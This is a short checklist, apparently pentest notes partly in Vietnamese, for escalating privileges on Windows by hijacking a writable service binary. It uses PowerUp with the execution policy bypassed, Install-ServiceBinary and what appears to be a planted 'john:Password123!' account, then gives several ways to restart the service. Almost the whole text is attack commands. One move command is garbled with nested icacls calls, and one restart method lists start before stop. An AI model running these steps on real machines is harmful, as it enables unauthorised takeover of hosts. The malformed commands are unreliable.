
- [ ] `whoami /priv`
      SeShutdownPrivilege           Shut down the system                 Disabled
Tìm dịch vụ có quyền ghi đè
- [ ] `powershell -ep bypass`
- [ ] `. .\PowerUp.ps1`
- [ ] `Invoke-AllChecks`
- [ ] `Get-ModifiableServiceFile`
- [ ] `icacls "C:\path\<service>.exe"`
- [ ] `Install-ServiceBinary -Name '<service>'`
- [ ] `john:Password123!`
- [ ] `move "icacls "C:\path\<service>.exe" "icacls "C:\path\<service>.exe.bak"`
      nếu không ghi đè được ngay
- Chạy lại dịch vụ
	- Method 1
		- [ ] `net stop <service>`
		- [ ] `net start <service>`
	- Method 2
		- [ ] `sc.exe stop <service>`
		- [ ] `sc.exe start <service>`
	- Method 3
		- [ ] `Start-Service <service>`
		- [ ] `Stop-Service <service>`
	- Method 4
		- [ ] `shutdown /r /t 0`
	